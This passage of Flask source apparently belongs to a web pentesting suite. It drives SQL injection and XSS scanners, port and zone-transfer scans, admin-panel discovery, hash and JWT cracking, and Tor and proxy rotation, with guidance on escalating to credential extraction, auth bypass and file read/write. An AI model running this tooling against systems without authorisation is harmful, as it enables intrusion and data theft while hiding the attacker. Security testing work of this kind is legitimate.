                    test_p = target_bp.copy()
                    test_p[target_param] = str(test_p.get(target_param, "1")) + pl["val"]
                    r2 = _send_request(target_url, target_method, test_p, hdrs, proxies, 6)
                    if r2 and r2.status_code in (403, 406, 429):
                        waf_blocked = True
                return pl, res, waf_blocked
            except Exception:
                return pl, None, False

        def _record_hit_for_target(pl, res, waf_blocked):
            ptype = pl["type"]
            pval  = pl["val"]
            with lock:
                stats["hits"] += 1
                if ptype not in results_by_category:
                    results_by_category[ptype] = []
                results_by_category[ptype].append({
                    "payload":     pval,
                    "type":        ptype,
                    "desc":        pl.get("desc", ""),
                    "db_type":     res.get("db_type", "Unknown"),
                    "severity":    res.get("severity", "HIGH"),
                    "detection":   res.get("payload_type", ptype),
                    "evidence":    res.get("error_message", ""),
                    "snippet":     res.get("evidence_snippet", ""),
                    "waf_blocked": waf_blocked,
                    "use_case":    _use_case_for(ptype),
                    "next_step":   _next_step_for(ptype, pval),
                })

        # Run fast payloads in parallel
        with ThreadPoolExecutor(max_workers=200) as ex:
            futures = {ex.submit(_run_payload_for_target, pl): pl for pl in fast_payloads}
            for fut in as_completed(futures):
                pl, res, waf_blocked = fut.result()
                with lock:
                    stats["tested"] += 1
                if res:
                    _record_hit_for_target(pl, res, waf_blocked)

        # Run time-based sequential
        for pl in time_payloads:
            pl_r, res, wb = _run_payload_for_target(pl)
            with lock:
                stats["tested"] += 1
            if res:
                _record_hit_for_target(pl_r, res, wb)

        total_hits = sum(len(v) for v in results_by_category.values())

        if total_hits > 0:
            col_finder_result = None
            injectable_cats   = {"Error", "Boolean", "Union", "WAF-Bypass", "DBMS-Enum"}
            if any(c in results_by_category for c in injectable_cats):
                try:
                    col_finder_result = _advanced_col_finder(target_url, target_param, target_method, target_bp, proxies)
                except Exception as _cfe:
                    col_finder_result = {"col_count": 0, "error": str(_cfe)}

            final_scan_data = {
                "url":                 target_url,
                "param":               target_param,
                "method":              target_method,
                "baseline_size":       baseline_size,
                "baseline_status":     baseline_status,
                "tested":              stats["tested"],
                "skipped":             stats["skipped"],
                "total_hits":          total_hits,
                "waf_detected":        waf_detected,
                "results_by_category": results_by_category,
                "vulnerable":          True,
                "col_finder":          col_finder_result,
            }
            vulnerable_target_found = True
            break
        else:
            # Save the clean scan data of the first target in case none are vulnerable
            if final_scan_data is None:
                final_scan_data = {
                    "url":                 target_url,
                    "param":               target_param,
                    "method":              target_method,
                    "baseline_size":       baseline_size,
                    "baseline_status":     baseline_status,
                    "tested":              stats["tested"],
                    "skipped":             stats["skipped"],
                    "total_hits":          0,
                    "waf_detected":        waf_detected,
                    "results_by_category": {},
                    "vulnerable":          False,
                    "col_finder":          None,
                }

    return jsonify(final_scan_data)


def _use_case_for(ptype):
    return {
        "Error":        "Triggers visible database error messages — use to fingerprint DBMS and extract version/schema",
        "Boolean":      "True/false response differential — use for blind data extraction when no error is shown",
        "Union":        "Append extra SELECT to original query — use to read arbitrary tables/columns directly",
        "Time":         "Causes deliberate server delay — use for fully blind injection where no output is visible",
        "OOB":          "Out-of-band data exfiltration — use when HTTP response carries no useful data",
        "WAF-Bypass":   "Bypasses WAF/filter rules via obfuscation — try these when standard payloads are blocked",
        "Admin-Finder": "Bypasses login/auth queries — use against login forms, session checks, role validation",
        "DBMS-Enum":    "Enumerates databases, tables, columns, credentials — use after confirming injection exists",
    }.get(ptype, "General SQL injection probe")


def _next_step_for(ptype, pval):
    if ptype == "Error":
        return "Payload confirmed error leak. Run DBMS-Enum payloads to extract tables and credentials."
    if ptype == "Boolean":
        return "Boolean blind confirmed. Use 'Find Columns' then build UNION extraction payload."
    if ptype == "Union":
        return "UNION injection works. Adjust column count and replace NULLs with target columns."
    if ptype == "Time":
        return "Time-based blind confirmed. Use conditional SLEEP to extract data bit-by-bit or run sqlmap --technique=T."
    if ptype == "OOB":
        return "Stacked query executed. Try LOAD_FILE / INTO OUTFILE for file read/write access."
    if ptype == "WAF-Bypass":
        return "WAF bypass succeeded. Apply this obfuscation technique to all other payload types."
    if ptype == "Admin-Finder":
        return "Auth bypass confirmed. Try logging in with this payload or escalate via role/privilege fields."
    if ptype == "DBMS-Enum":
        return "Schema data leaked. Extract table names → column names → data rows."
    return "Investigate further with manual testing."


# PORT & DNS SCANNER
@app.route("/port_scanner", methods=["GET", "POST"])
@stealth_mode_enforcer
def port_scanner():
    if "user" not in session: return redirect("/login")
    result = None
    if request.method == "POST":
        url = str(request.form.get("url", "")) 
        emergency_bypass = request.form.get("emergency") == "true"
        hostname = urlparse(url).hostname if "://" in url else url.split('/')[0]
        if "://" not in url: url = "http://" + hostname
            
        is_safe, ssrf_msg = is_safe_target(url)
        if not is_safe: return f"SSRF Protection Alert: {ssrf_msg}", 400

        scan_type = request.form.get("scan_type", "top100")
        from modules.recon import advanced_port_scan, dns_zone_transfer, advanced_dns_lookup
        max_threads = min(int(get_setting("scan_threads", "25")), 30)

        proxies = get_proxies()
        shield_active = bool(proxies)
        
        if shield_active and not emergency_bypass:
            is_ok, health_err = verify_proxy_health(proxies)
            if not is_ok:
                result = {"url": url, "hostname": hostname, "ip": "[PROTECTED]", "status": "proxy_failure", "error": health_err, "scan_type": scan_type}
                return render_template("port_scanner.html", result=result, now_date=datetime.now().strftime("%Y-%m-%d"))

        target_ip = "Unknown (Masked)"
        try: target_ip = socket.gethostbyname(hostname)
        except: pass
            
        with concurrent.futures.ThreadPoolExecutor(max_workers=3) as executor:
            f_ports = executor.submit(advanced_port_scan, hostname, scan_type, max_threads)
            f_zone = executor.submit(dns_zone_transfer, hostname)
            f_dns = executor.submit(advanced_dns_lookup, hostname)
            ports = f_ports.result()
            zone_transfer = f_zone.result()
            dns_records = f_dns.result()
        
        result = {"url": url, "hostname": hostname, "ip": target_ip, "ports": ports, "zone_transfer": zone_transfer, "dns_records": dns_records, "scan_type": scan_type, "shield_active": shield_active}
    return render_template("port_scanner.html", result=result, now_date=datetime.now().strftime("%Y-%m-%d"))

# ADMIN PANEL FINDER
@app.route("/admin_finder", methods=["GET", "POST"])
@stealth_mode_enforcer
def admin_finder():
    if "user" not in session: return redirect("/login")
    result = None
    if request.method == "POST":
        url = str(request.form.get("url", "")).strip()
        proxy = request.form.get("proxy", "").strip()
        method = request.form.get("method", "GET").strip()
        scan_type = request.form.get("scan_type", "admin").strip().lower()
        
        if not url: return "URL required", 400
        if not url.startswith("http"): url = "http://" + url
            
        is_safe, ssrf_msg = is_safe_target(url)
        if not is_safe: return f"SSRF Protection Alert: {ssrf_msg}", 400

        from modules.admin_finder import fast_admin_find
        proxies = {"http": proxy, "https": proxy} if proxy else get_proxies()
        
        found = fast_admin_find(url, proxies=proxies, method=method, scan_type=scan_type)
        
        # Identify "original" (best) link — usually first 200 OK or just first result
        best = next((p["url"] for p in found if p["status_code"] in (200, 204)), None)
        if not best and found: best = found[0]["url"]

        result = {
            "url": url,
            "status": "COMPLETED",
            "count": len(found),
            "found_panels": found,
            "original_link": best,
            "method": method,
            "scan_type": scan_type
        }
    return render_template("admin_finder.html", result=result, now_date=datetime.now().strftime("%Y-%m-%d"))

# HASH CRACKER & CRYPTO
@app.route("/hash_cracker", methods=["GET", "POST"])
def hash_cracker():
    if "user" not in session: return redirect("/login")
    result = None
    if request.method == "POST":
        action = request.form.get("action")
        from modules.crypto import identify_hash, crack_hash
        import hashlib
        if action == "crack":
            target_hash = request.form.get("hash", "").strip()
            dict_type = request.form.get("dict_type", "builtin")
            uploaded_file_path = None
            if dict_type == "upload" and 'wordlist_file' in request.files:
                file = request.files['wordlist_file']
                if file and file.filename:
                    os.makedirs('wordlists', exist_ok=True)
                    uploaded_file_path = os.path.join('wordlists', 'temp_upload.txt')
                    file.save(uploaded_file_path)
            alg = identify_hash(target_hash)
            cracked = crack_hash(target_hash, dict_type=dict_type, custom_file=uploaded_file_path)
            if uploaded_file_path and os.path.exists(uploaded_file_path): os.remove(uploaded_file_path)
            result = {"action": "crack", "hash": target_hash, "algorithm": alg, "cracked_pwd": cracked}
        elif action == "generate":
            plaintext = request.form.get("plaintext", "")
            alg = request.form.get("alg", "md5")
            pt_bytes = plaintext.encode('utf-8')
            generated_hash = ""
            if alg == "md5": generated_hash = hashlib.md5(pt_bytes).hexdigest()
            elif alg == "sha1": generated_hash = hashlib.sha1(pt_bytes).hexdigest()
            elif alg == "sha256": generated_hash = hashlib.sha256(pt_bytes).hexdigest()
            result = {"action": "generate", "plaintext": plaintext, "alg": alg, "hash": generated_hash}
    return render_template("hash_cracker.html", result=result, now_date=datetime.now().strftime("%Y-%m-%d"))

# EXPLOIT & CVE SEARCH
@app.route("/cve_search", methods=["GET", "POST"])
def cve_search():
    if "user" not in session: return redirect("/login")
    result = None
    if request.method == "POST":
        keyword = request.form.get("keyword", "")
        emergency_bypass = request.form.get("emergency") == "true"
        proxies = get_proxies()
        shield_active = bool(proxies)
        
        if shield_active and not emergency_bypass:
            is_ok, health_err = verify_proxy_health(proxies)
            if not is_ok:
                result = {"keyword": keyword, "status": "proxy_failure", "error": health_err, "emergency_mode": False}
                return render_template("cve_search.html", result=result, now_date=datetime.now().strftime("%Y-%m-%d"))
        
        if emergency_bypass: proxies = None
        from modules.cve_lookup import search_cve_by_keyword
        result = search_cve_by_keyword(keyword, proxies)
        if isinstance(result, dict):
            result["emergency_mode"] = emergency_bypass
            result["shield_active"] = shield_active
    return render_template("cve_search.html", result=result, now_date=datetime.now().strftime("%Y-%m-%d"))


# XSS INJECTION SCANNER
@app.route("/xss_scanner", methods=["GET", "POST"])
@stealth_mode_enforcer
def xss_scanner():
    result = None
    if request.method == "POST":
        url = str(request.form.get("url", "")) 
        method = "POST" if request.form.get("method") == "POST" else "GET"
        payload_category = request.form.get("category", "Basic")
        specific_param = request.form.get("param", "").strip() or None
        proxies = get_proxies()
        if not url.startswith("http"): url = "http://" + url
        
        is_safe, ssrf_msg = is_safe_target(url)
        if not is_safe: return f"SSRF Protection Alert: {ssrf_msg}", 400

        from modules.xss_scanner import check_xss_advanced
        raw_params = request.form.get("post_data", "").strip()
        parsed_params = {}
        if method == "POST" and raw_params:
             from urllib.parse import parse_qsl
             parsed_params = dict(parse_qsl(raw_params))
        is_vulnerable = False
        proxy_url = proxies.get("http") if proxies else None
        vuln_results = check_xss_advanced(url=url, method=method, params=parsed_params if method == "POST" else None, proxy=proxy_url, payload_category=payload_category, specific_param=specific_param)
        if vuln_results and "error" not in vuln_results[0]: is_vulnerable = len(vuln_results) > 0
        status = "VULNERABLE" if is_vulnerable else "No XSS Vuln" if not vuln_results or "error" not in vuln_results[0] else vuln_results[0].get("error", "Error")
        result = {"url": url, "status": status, "vulnerable": is_vulnerable, "results": vuln_results, "details": f"Ran {payload_category} XSS attack matrices against target."}
    return render_template("xss_scanner.html", result=result)



# SUBDOMAIN TAKEOVER
@app.route("/takeover_analyzer", methods=["GET", "POST"])
def takeover_analyzer():
    if "user" not in session: return redirect("/login")
    result = None
    if request.method == "POST":
        domain = str(request.form.get("domain", ""))
        from modules.takeover_analyzer import check_subdomain_takeover
        results = check_subdomain_takeover(domain)
        result = {"domain": domain, "vulns": results, "count": len(results)}
    return render_template("takeover_analyzer.html", result=result)

# JWT ATTACKER
@app.route("/jwt_attacker", methods=["GET", "POST"])
def jwt_attacker():
    if "user" not in session: return redirect("/login")
    result = None
    if request.method == "POST":
        token = str(request.form.get("token", "")).strip()
        action = request.form.get("action", "decode")
        from modules.jwt_attacker import parse_jwt, bruteforce_jwt
        parsed = parse_jwt(token)
        if action == "brute" and "error" not in parsed:
            wordlist = request.form.get("wordlist", "secret,password,123456").split(',')
            cracked = bruteforce_jwt(token, [w.strip() for w in wordlist])
            parsed["cracked"] = cracked
        result = {"token": token, "data": parsed, "action": action}
    return render_template("jwt_attacker.html", result=result)



# SSL GRADER
@app.route("/ssl_grader", methods=["GET", "POST"])
def ssl_grader():
    if "user" not in session: return redirect("/login")
    result = None
    if request.method == "POST":
        hostname = str(request.form.get("hostname", ""))
        if "://" in hostname:
             hostname = urlparse(hostname).hostname
        from modules.ssl_grader import grade_ssl
        results = grade_ssl(hostname)
        result = {"hostname": hostname, "grader": results}
    return render_template("ssl_grader.html", result=result)

# PHISHING CHECK
@app.route("/phishing",methods=["GET","POST"])
def phishing():
    result=None
    if request.method=="POST":
        url = str(request.form.get("url", ""))
        if not url.startswith("http"): url = "http://" + url
        parsed_url = urlparse(url)
        hostname = str(parsed_url.hostname or "")
        suspicious=["login","verify","bank", "account", "update", "secure", "credential", "auth"]
        score=0
        for word in suspicious:
            if word in url.lower(): score+=1
        if len(url) > 75: score += 1
        if hostname.count('.') > 3 or hostname.count('-') > 2: score += 2
        if re.match(r"^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}$", hostname): score += 3
        domain_age_msg = "Unknown"
        try:
             w = whois.whois(hostname)
             if w.creation_date:
                  creation_date = w.creation_date[0] if isinstance(w.creation_date, list) else w.creation_date
                  age_days = (datetime.now() - creation_date).days
                  domain_age_msg = f"{age_days} days old"
                  if age_days < 30: score += 3
             else: score += 1
        except: pass
        status="Safe URL"
        if score >= 4: status="Severe Phishing Threat"
        elif score >= 2: status="Possible Phishing Website"
        result={"url":url, "status":status, "score": score, "domain_age": domain_age_msg, "hostname": hostname}
    return render_template("phishing.html",result=result)





# ANTIVIRUS & MALWARE SCANNER
@app.route("/antivirus", methods=["GET", "POST"])
def antivirus():
    results = None
    if request.method == "POST":
        uploaded_files = request.files.getlist("files")
        results = []
        for file in uploaded_files:
            if file.filename:
                content = file.read()
                res = scan_file_bytes(file.filename, content)
                results.append(res)
    return render_template("antivirus.html", results=results)

# AI CHATBOT API
@app.route("/api/chat", methods=["POST"])
def api_chat():
    try:
        if not request.is_json: return {"error": "Request must be JSON"}, 400
        data = request.get_json()
        user_msg = data.get("message", "")
        if not user_msg: return {"error": "Message is empty"}, 400
        system_prompt = "You are an expert AI Cybersecurity Assistant integrated directly into a vulnerability scanning tool. Your job is to answer the user's questions about vulnerabilities clearly, concisely, and accurately."
        ai_resp, ai_err = get_ai_response(user_msg, system_prompt=system_prompt)
        if ai_err: return {"error": ai_err}, 500
        return {"response": ai_resp}
    except Exception as e:
        return {"error": "An internal server error occurred while processing your request."}, 500

# REVIEW SYSTEM
@app.route("/review",methods=["GET","POST"])
def review():
    conn = get_db_connection()
    c=conn.cursor()
    if request.method=="POST":
        name=request.form["name"]
        rating=request.form["rating"]
        comment=request.form["comment"]
        c.execute("INSERT INTO reviews(name,rating,comment,date) VALUES(?,?,?,?)", (name,rating,comment,datetime.now().strftime("%Y-%m-%d %H:%M")))
        conn.commit()
    c.execute("SELECT * FROM reviews ORDER BY id DESC")
    reviews=c.fetchall()
    conn.close()
    return render_template("review.html",reviews=reviews)

# SETTINGS SYSTEM
@app.route("/settings", methods=["GET", "POST"])
def settings():
    if "user" not in session: return redirect("/login")
    if request.method == "POST":
        try:
            set_setting("scan_threads", request.form.get("scan_threads", "25").strip())
            set_setting("timeout", request.form.get("timeout", "10").strip())
            set_setting("spoofed_ip", request.form.get("spoofed_ip", "").strip())
            set_setting("proxy_port", request.form.get("proxy_port", "").strip())
            set_setting("global_proxy", request.form.get("global_proxy", "").strip())
            set_setting("proxy_country", request.form.get("proxy_country", "US").strip())
            set_setting("proxy_enabled", "on" if request.form.get("proxy_enabled") else "off")
            return redirect(url_for('settings', saved='true'))
        except Exception as e:
            return f"Error saving settings: {str(e)}", 500
    return render_template("settings.html", threads=get_setting("scan_threads", "25"), timeout=get_setting("timeout", "10"), spoofed_ip=get_setting("spoofed_ip", "1.1.1.1"), proxy_port=get_setting("proxy_port", ""), global_proxy=get_setting("global_proxy", ""), proxy_country=get_setting("proxy_country", "US"), proxy_enabled=get_setting("proxy_enabled", "off"))

@app.route("/modules_techs")
def modules_techs():
    if "user" not in session: return redirect("/login")
    modules_dir = os.path.join(app.root_path, "modules")
    py_files = []
    if os.path.exists(modules_dir):
        py_files = [f for f in os.listdir(modules_dir) if f.endswith(".py")]
    return render_template("modules_techs.html", total_py_modules=len(py_files))

@app.route('/api/my-ip')
def api_my_ip():
    import requests
    from flask import jsonify
    providers = ["https://api.ipify.org", "https://ifconfig.me/ip", "https://icanhazip.com", "https://ident.me", "https://checkip.amazonaws.com"]
    proxy_enabled = get_setting("proxy_enabled", "off") == "on"
    proxies       = get_proxies()
    debug_logs    = []

    if proxy_enabled and proxies: debug_logs.append(f"Proxy tunnel active: {proxies.get('http', 'unknown')}")
    elif proxy_enabled: debug_logs.append("Proxy enabled but no proxy URL/port configured â€” using direct connection.")
    else: debug_logs.append("Proxy disabled â€” using direct connection.")

    for provider_url in providers:
        try:
            debug_logs.append(f"Probing {provider_url}...")
            response = requests.get(provider_url, timeout=10, proxies=proxies)
            if response.status_code == 200:
                ip_addr = response.text.strip()
                if "<" in ip_addr: ip_addr = ip_addr.split("<")[0].strip()
                return jsonify({"ip": ip_addr, "proxy_active": proxy_enabled, "provider": provider_url.split('//')[1].split('/')[0], "status": "success", "logs": debug_logs})
            else: debug_logs.append(f"Provider returned HTTP {response.status_code}")
        except requests.exceptions.ProxyError as pe:
            error_msg = str(pe)
            detailed_err = "Proxy Connection Refused. Ensure your gateway (Tor/VPN) is running."
            if "socks" in error_msg.lower() and not HAS_SOCKS: detailed_err = "PySocks is NOT installed. SOCKS5 support is disabled."
            elif "timeout" in error_msg.lower(): detailed_err = "Proxy Handshake Timeout. Gateway is responding too slowly."
            debug_logs.append(f"Proxy Error: {detailed_err}")
            break
        except requests.exceptions.ConnectTimeout:
            debug_logs.append("Timeout reaching provider (Proxy might be lagging).")
            continue
        except Exception as exc:
            debug_logs.append(f"Unexpected Error: {exc}")
            continue

    if proxy_enabled and proxies:
        debug_logs.append("ATTEMPTING DIRECT CONNECTION (bypassing proxy) to verify base internet...")
        for fallback_url in ["https://api.ipify.org", "https://checkip.amazonaws.com"]:
            try:
                direct_resp = requests.get(fallback_url, timeout=5, proxies=None)
                if direct_resp.status_code == 200:
                    return jsonify({"error": "IDENTITY EXPOSED: Your Proxy/VPN tunnel is dead, but your direct internet is still working.", "detailed_error": "Tunnel Connection Refused", "status": "offline", "proxy_active": True, "direct_ip_verified": direct_resp.text.strip(), "logs": debug_logs}), 200
            except Exception:
                debug_logs.append("Direct internet test also failed (No internet connection).")
    return jsonify({"error": "CRITICAL: Connection Failed. Check your base network or restart the proxy gateway.", "status": "error", "proxy_active": proxy_enabled, "logs": debug_logs}), 200

@app.route('/api/fetch-proxies')
def fetch_proxies():
    import requests
    from flask import request, jsonify
    country = request.args.get('country', 'US').upper()
    proxies = []
    try:
        api_url = f"https://proxylist.geonode.com/api/proxy-list?limit=15&page=1&sort_by=lastChecked&sort_type=desc&country={country}&protocols=http%2Chttps%2Csocks4%2Csocks5"
        response = requests.get(api_url, timeout=5)
        if response.status_code == 200:
            data = response.json()
            for p in data.get('data', []):
                protocol = p.get('protocols', ['http'])[0]
                proxies.append({"url": f"{protocol}://{p['ip']}:{p['port']}", "ip": p['ip'], "port": p['port'], "latency": p.get('latency', 'N/A'), "uptime": p.get('upTime', 'N/A'), "protocol": protocol})
    except: pass

    if not proxies:
        try:
            for p_type in ['http', 'socks5']:
                ps_url = f"https://api.proxyscrape.com/v2/?request=getproxies&protocol={p_type}&timeout=5000&country={country}&ssl=all&anonymity=all"
                resp = requests.get(ps_url, timeout=8)
                if resp.status_code == 200 and resp.text.strip():
                    lines = resp.text.strip().replace('\r\n', '\n').split('\n')
                    for line in lines[:10]:
                        line = line.strip()
                        if ':' in line:
                            ip_part, port_part = line.split(':', 1)
                            proxies.append({"url": f"{p_type}://{line}", "ip": ip_part, "port": port_part, "latency": "Fast", "uptime": "High", "protocol": p_type})
        except Exception: pass
    return jsonify({"proxies": proxies, "country": country})

@app.route('/api/verify-proxy')
def api_verify_proxy():
    proxy_url = request.args.get('url', '').strip()
    if not proxy_url: return jsonify({"status": "error", "message": "No proxy URL provided"}), 400
    if "://" not in proxy_url: proxy_url = f"http://{proxy_url}"
    proxies = {"http": proxy_url, "https": proxy_url}
    start = time.time()
    try:
        resp = requests.get("https://api.ipify.org", timeout=8, proxies=proxies)
        latency = int((time.time() - start) * 1000)
        if resp.status_code == 200: return jsonify({"status": "success", "ip": resp.text.strip(), "latency": latency, "anonymity": "High"})
    except Exception as e:
        return jsonify({"status": "failed", "error": str(e), "latency": "Timeout"})
    return jsonify({"status": "failed", "error": "Unknown verification error"})

@app.route('/api/smart-connect')
def api_smart_connect():
    country = request.args.get('country', 'US').upper()
    try:
        ps_url = f"https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=5000&country={country}&ssl=all&anonymity=all"
        resp = requests.get(ps_url, timeout=5)
        if resp.status_code != 200 or not resp.text.strip(): return jsonify({"error": "No proxies available for smart connect."}), 404
        lines = resp.text.strip().replace('\r\n', '\n').split('\n')
        candidates = [line.strip() for line in lines if ':' in line][:5]
        for proxy_addr in candidates:
            p_url = f"http://{proxy_addr}"
            try:
                requests.get("https://api.ipify.org", timeout=4, proxies={"http": p_url, "https": p_url})
                return jsonify({"status": "success", "proxy": p_url, "host": proxy_addr.split(':')[0], "port": proxy_addr.split(':')[1]})
            except: continue
        return jsonify({"error": "All candidates failed health check."}), 404
    except Exception as e: return jsonify({"error": str(e)}), 500

@app.route('/api/tor-status')
def api_tor_status():
    ports = [9050, 9150, 9051, 9151]
    active_ports = []
    for port in ports:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.settimeout(0.5)
            if s.connect_ex(('127.0.0.1', port)) == 0: active_ports.append(port)
    if active_ports: return jsonify({"status": "online", "ports": active_ports, "best_port": active_ports[0], "message": f"Tor detected on port {active_ports[0]}"})
    return jsonify({"status": "offline", "message": "Tor is not running locally."})

@app.route('/api/tor/launch')
def api_tor_launch():
    """Launch Tor Browser from known install paths."""
    import subprocess, shutil

    target_url = request.args.get('url', '')

    # Candidate paths — user's exact path is first priority
    candidates = [
        r"C:\Users\MYPC\Desktop\Tor Browser\Browser\firefox.exe",
        r"C:\Program Files\Tor Browser\Browser\firefox.exe",
        r"C:\Program Files (x86)\Tor Browser\Browser\firefox.exe",
        os.path.expanduser(r"~\Desktop\Tor Browser\Browser\firefox.exe"),
        os.path.expanduser(r"~\Downloads\Tor Browser\Browser\firefox.exe"),
        # Linux / macOS fallbacks
        "/usr/bin/tor-browser",
        "/opt/tor-browser/Browser/start-tor-browser",
    ]

    launched = False
    used_path = None
    for path in candidates:
        if os.path.isfile(path):
            try:
                cmd = [path]
                if target_url:
                    cmd.append("--allow-remote")
                    cmd.append(target_url)
                
                subprocess.Popen(
                    cmd,
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL,
                    # Detach so Flask doesn't wait for it
                    creationflags=subprocess.DETACHED_PROCESS if platform.system() == "Windows" else 0,
                )
                launched = True
                used_path = path
                break
            except Exception as e:
                return jsonify({"success": False, "message": f"Found at {path} but failed to launch: {e}"})

    if launched:
        return jsonify({"success": True, "message": f"Tor Browser launched from: {used_path}"})
    return jsonify({
        "success": False,
        "message": "Tor Browser not found. Please install it or open it manually from: C:\\Users\\MYPC\\Desktop\\Tor Browser\\Browser\\firefox.exe"
    })

@app.route('/api/tor/switch-identity', methods=['POST'])
def api_tor_switch_identity():
    """Send NEWNYM signal to Tor control port to get a new circuit/identity."""
    import socket as _socket
    import binascii
    import os

    cookie_paths = [
        r"C:\Users\MYPC\Desktop\Tor Browser\Browser\TorBrowser\Data\Tor\control_auth_cookie",
        r"C:\Program Files\Tor Browser\Browser\TorBrowser\Data\Tor\control_auth_cookie",
        r"C:\Program Files (x86)\Tor Browser\Browser\TorBrowser\Data\Tor\control_auth_cookie",
        os.path.expanduser(r"~\Desktop\Tor Browser\Browser\TorBrowser\Data\Tor\control_auth_cookie"),
        os.path.expanduser(r"~\Downloads\Tor Browser\Browser\TorBrowser\Data\Tor\control_auth_cookie"),
    ]

    cookie_hex = ""
    for cp in cookie_paths:
        if os.path.exists(cp):
            try:
                with open(cp, 'rb') as f:
                    cookie_hex = binascii.b2a_hex(f.read()).decode('utf-8')
                break
            except Exception: pass

    control_ports = [9051, 9151]
    for port in control_ports:
        try:
            with _socket.create_connection(("127.0.0.1", port), timeout=3) as s:
                if cookie_hex:
                    s.sendall(f'AUTHENTICATE {cookie_hex}\r\n'.encode('utf-8'))
                else:
                    s.sendall(b'AUTHENTICATE ""\r\n')
                
                resp = s.recv(128).decode()
                if resp.startswith("250"):
                    s.sendall(b'SIGNAL NEWNYM\r\n')
                    resp2 = s.recv(128).decode()
                    if "250" in resp2:
                        return jsonify({"success": True, "message": f"New Tor identity requested via port {port}."})
        except Exception:
            continue
    return jsonify({"success": False, "error": "Tor control port not reachable or authentication failed (Cookie/Password error)."})

@app.route('/proxy_manager', methods=['GET', 'POST'])
def proxy_manager_route():
    if 'user' not in session: return redirect('/login')
    if request.method == 'POST':
        action = request.form.get('action')
        if action == 'add_proxy':
            proxy_url, username, password = request.form.get('proxy_url', '').strip(), request.form.get('username', '').strip(), request.form.get('password', '').strip()
            try:
                from modules.proxy_manager import configure_proxy
                success = configure_proxy(proxy_url, username if username else None, password if password else None)
                if success: return jsonify({"status": "success", "message": "Proxy added successfully"})
                else: return jsonify({"status": "error", "message": "Failed to add proxy"}), 400
            except Exception as e: return jsonify({"status": "error", "message": str(e)}), 500
        elif action == 'health_check':
            try:
                from modules.proxy_manager import run_proxy_health_checks
                run_proxy_health_checks()
                return jsonify({"status": "success", "message": "Health checks completed"})
            except Exception as e: return jsonify({"status": "error", "message": str(e)}), 500
        elif action == 'get_status':
            try:
                from modules.proxy_manager import get_proxy_status
                return jsonify(get_proxy_status())
            except Exception as e: return jsonify({"status": "error", "message": str(e)}), 500
    return render_template('proxy_manager.html')

@app.route('/api/proxy_status')
def api_proxy_status():
    try:
        from modules.proxy_manager import get_proxy_status
        return jsonify(get_proxy_status())
    except Exception as e: return jsonify({"error": str(e)}), 500

# â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•
# PHASE 2 ADVANCED MODULES
# â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•

from modules.topology_builder import build_topology_json
@app.route('/api/topology/<int:scan_id>')
def api_topology(scan_id):
    if "user" not in session: return jsonify({"error": "Unauthorized"}), 401
    conn = get_db_connection()
    c = conn.cursor()
    c.execute("SELECT full_report FROM scans WHERE id=?", (scan_id,))
    row = c.fetchone()
    conn.close()
    if not row or not row[0]: return jsonify({"error": "Scan not found"}), 404
    try: return jsonify(build_topology_json(json.loads(row[0]), scan_id))
    except Exception as e: return jsonify({"error": str(e)}), 500

@app.route('/topology/<int:scan_id>')
def topology_view(scan_id):
    if "user" not in session: return redirect("/login")
    return render_template("topology.html", scan_id=scan_id)

from modules.monitor_engine import ensure_monitoring_tables, save_scan_snapshot, run_delta_engine, dispatch_alerts, add_monitor_target, remove_monitor_target, get_monitor_targets, get_recent_alerts, start_monitoring_scheduler
try: ensure_monitoring_tables(DB_PATH)
except Exception as _e: print(f"Monitor table init error: {_e}")

@app.route('/api/monitor/targets', methods=['GET'])
def api_monitor_targets():
    if "user" not in session: return jsonify({"error": "Unauthorized"}), 401
    return jsonify(get_monitor_targets(DB_PATH))

@app.route('/api/monitor/add', methods=['POST'])
def api_monitor_add():
    if "user" not in session: return jsonify({"error": "Unauthorized"}), 401
    data = request.get_json() or {}
    url = data.get("url", "").strip()
    if not url: return jsonify({"success": False, "message": "URL is required"}), 400
    ok, msg = add_monitor_target(DB_PATH, url, interval_hours=int(data.get("interval_hours", 24)), webhook_url=data.get("webhook_url", ""), webhook_type=data.get("webhook_type", "discord"))
    return jsonify({"success": ok, "message": msg})

@app.route('/api/monitor/remove', methods=['POST'])
def api_monitor_remove():
    if "user" not in session: return jsonify({"error": "Unauthorized"}), 401
    remove_monitor_target(DB_PATH, (request.get_json() or {}).get("url", ""))
    return jsonify({"success": True})

@app.route('/api/monitor/alerts', methods=['GET'])
def api_monitor_alerts():
    if "user" not in session: return jsonify({"error": "Unauthorized"}), 401
    return jsonify(get_recent_alerts(DB_PATH, limit=50))

@app.route('/api/monitor/snapshot/<int:scan_id>', methods=['POST'])
def api_monitor_snapshot(scan_id):
    if "user" not in session: return jsonify({"error": "Unauthorized"}), 401
    conn = get_db_connection()
    c = conn.cursor()
    c.execute("SELECT full_report, url FROM scans WHERE id=?", (scan_id,))
    row = c.fetchone()
    conn.close()
    if not row: return jsonify({"error": "Scan not found"}), 404
    scan_result, url = json.loads(row[0]), row[1]
    changes = run_delta_engine(DB_PATH, url, scan_result)
    save_scan_snapshot(DB_PATH, url, scan_result)
    return jsonify({"changes": changes, "change_count": len(changes)})

@app.route('/api/monitor/test_webhook', methods=['POST'])
def api_monitor_test_webhook():
    if "user" not in session: return jsonify({"error": "Unauthorized"}), 401
    data = request.get_json() or {}
    from modules.monitor_engine import send_discord_alert, send_telegram_alert
    test_changes = [{"type": "TEST_ALERT", "message": "âœ… CyberScan webhook test successful!", "severity": "INFO"}]
    if data.get("webhook_type", "discord") == "discord": ok = send_discord_alert(data.get("webhook_url", ""), "Test Target", test_changes)
    else: ok = send_telegram_alert(data.get("bot_token", ""), data.get("chat_id", ""), "Test Target", test_changes)
    return jsonify({"success": ok, "message": "Webhook sent" if ok else "Webhook failed"})

from modules.attack_chain_engine import run_attack_chain_analysis
